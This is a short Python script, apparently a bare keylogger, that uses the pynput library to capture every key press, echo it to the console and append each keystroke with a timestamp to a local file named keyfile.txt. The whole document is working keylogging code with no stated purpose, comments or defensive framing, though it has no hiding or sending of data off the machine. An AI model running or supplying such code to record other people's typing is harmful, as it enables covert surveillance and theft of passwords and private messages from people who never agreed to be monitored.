from pynput import keyboard
from datetime import datetime

def keypressed(key):
    print(str(key))
    with open("keyfile.txt", 'a') as logKey:
        try:
            char = key.char
        except AttributeError:
            char = str(key)

        logKey.write(f'"{char}" {datetime.now()}\n')

if __name__ == "__main__":
    listener = keyboard.Listener(on_press=keypressed)
    listener.start()
    input()
